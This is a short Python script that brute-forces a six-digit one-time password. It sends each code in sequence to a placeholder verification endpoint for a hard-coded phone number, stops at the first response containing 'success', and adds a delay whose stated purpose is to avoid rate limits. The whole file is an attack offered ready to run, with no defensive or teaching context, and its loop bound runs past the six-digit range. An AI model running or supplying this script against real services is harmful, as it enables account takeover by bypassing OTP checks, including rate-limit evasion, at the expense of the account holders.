import requests
import time

phone = "+91 6303858361"  # Test number
for code in range(100000, 1000100):  # OTP brute range
    resp = requests.post("https://target.com/verify", json={"phone": phone, "otp": str(code)})
    if "success" in resp.text:
        print(f"Valid OTP: {code}")
        break
    time.sleep(0.1)  # Avoid rate limits